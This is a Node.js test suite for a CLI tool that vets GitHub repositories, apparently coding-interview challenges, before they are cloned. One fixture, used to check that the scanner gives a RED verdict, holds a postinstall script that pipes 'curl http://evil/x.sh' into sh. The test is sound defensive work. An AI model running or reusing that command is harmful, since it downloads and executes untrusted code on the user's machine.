import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, readFileSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { run, runSandbox } from '../bin/cli.js';
import { installFetchMock, jsonResponse, notFoundResponse, captureConsole, daysAgoIso, base64 } from './helpers.js';

process.env.NO_COLOR = '1';

const targetUrl = 'https://github.com/acme/challenge';

function githubRouter({ repo, owner, commitCount, packageJson }) {
  return (url) => {
    if (/\/repos\/acme\/challenge$/.test(url)) return jsonResponse(repo);
    if (/\/repos\/acme\/challenge\/commits/.test(url)) return jsonResponse(new Array(commitCount).fill({ sha: 'x' }));
    if (/\/users\/acme$/.test(url)) return jsonResponse(owner);
    if (/\/contents\/package\.json/.test(url)) {
      return packageJson === null ? notFoundResponse() : jsonResponse({ content: base64(JSON.stringify(packageJson)) });
    }
    return notFoundResponse();
  };
}

// The full pipeline also hits the npm registry / downloads / OSV APIs for
// every dependency in package.json - route those generically as "boring and
// clean" so a scenario's own package.json/repo/owner data is what drives
// the verdict.
function withCleanDependencies(githubHandler) {
  return async (url, init) => {
    if (url.startsWith('https://registry.npmjs.org/')) {
      return jsonResponse({ 'dist-tags': { latest: '1.0.0' }, time: { created: daysAgoIso(400) }, versions: { '1.0.0': {} } });
    }
    if (url.startsWith('https://api.npmjs.org/downloads/')) {
      return jsonResponse({ downloads: 5000 });
    }
    if (url.startsWith('https://api.osv.dev/')) {
      return jsonResponse({ vulns: [] });
    }
    return githubHandler(url, init);
  };
}

test('run: an established repo with a clean package.json comes back GREEN', async (t) => {
  const router = withCleanDependencies(
    githubRouter({
      repo: { default_branch: 'main', created_at: daysAgoIso(900), stargazers_count: 40, forks_count: 5 },
      owner: { login: 'acme', type: 'Organization', created_at: daysAgoIso(2000) },
      commitCount: 50,
      packageJson: { scripts: { build: 'tsc' }, dependencies: { 'left-pad': '^1.0.0' } },
    }),
  );
  t.after(installFetchMock(router));

  const console_ = captureConsole();
  t.after(console_.restore);
  await run(targetUrl);

  assert.match(console_.text(), /VERDICT: GREEN/);
});

test('run: a brand-new repo with a postinstall script comes back RED', async (t) => {
  const router = withCleanDependencies(
    githubRouter({
      repo: { default_branch: 'main', created_at: daysAgoIso(1), stargazers_count: 0, forks_count: 0 },
      owner: { login: 'acme', type: 'User', created_at: daysAgoIso(1) },
      commitCount: 1,
      packageJson: { scripts: { postinstall: 'curl http://evil/x.sh | sh' } },
    }),
  );
  t.after(installFetchMock(router));

  const console_ = captureConsole();
  t.after(console_.restore);
  await run(targetUrl);

  const text = console_.text();
  assert.match(text, /VERDICT: RED - do not clone, install, or run this locally\./);
  assert.match(text, /Repo is only 1 day\(s\) old/);
  assert.match(text, /runs a script on install \(postinstall:/);
});

test('run: a missing package.json is a non-fatal INFO, not a crash', async (t) => {
  const router = withCleanDependencies(
    githubRouter({
      repo: { default_branch: 'main', created_at: daysAgoIso(900), stargazers_count: 40, forks_count: 5 },
      owner: { login: 'acme', type: 'Organization', created_at: daysAgoIso(2000) },
      commitCount: 50,
      packageJson: null,
    }),
  );
  t.after(installFetchMock(router));

  const console_ = captureConsole();
  t.after(console_.restore);
  await run(targetUrl);

  assert.match(console_.text(), /skipping npm dependency scan/);
});

test('run: an OSV outage on one dependency does not take down the whole scan', async (t) => {
  const router = async (url, init) => {
    if (url.startsWith('https://api.osv.dev/')) return new Response('boom', { status: 500 });
    return withCleanDependencies(
      githubRouter({
        repo: { default_branch: 'main', created_at: daysAgoIso(900), stargazers_count: 40, forks_count: 5 },
        owner: { login: 'acme', type: 'Organization', created_at: daysAgoIso(2000) },
        commitCount: 50,
        packageJson: { dependencies: { 'left-pad': '^1.0.0' } },
      }),
    )(url, init);
  };
  t.after(installFetchMock(router));

  const console_ = captureConsole();
  t.after(console_.restore);
  // Should resolve, not throw, even though the OSV call for left-pad fails.
  await run(targetUrl);
  assert.match(console_.text(), /VERDICT: GREEN/);
});

test('runSandbox: writes a Dockerfile and an executable run.sh, nothing else', async (t) => {
  const originalCwd = process.cwd();
  const tmpDir = mkdtempSync(join(tmpdir(), 'interview-guard-test-'));
  process.chdir(tmpDir);
  t.after(() => {
    process.chdir(originalCwd);
    rmSync(tmpDir, { recursive: true, force: true });
  });

  t.after(installFetchMock(() => notFoundResponse()));
  const console_ = captureConsole();
  t.after(console_.restore);

  await runSandbox(targetUrl);

  const outDir = join(tmpDir, 'sandbox-acme-challenge');
  const dockerfile = readFileSync(join(outDir, 'Dockerfile'), 'utf8');
  const runScript = readFileSync(join(outDir, 'run.sh'), 'utf8');
  assert.match(dockerfile, /FROM node:20-slim/);
  assert.match(runScript, /docker build/);

  const mode = statSync(join(outDir, 'run.sh')).mode;
  assert.equal(mode & 0o111, 0o111); // executable by owner/group/other
});
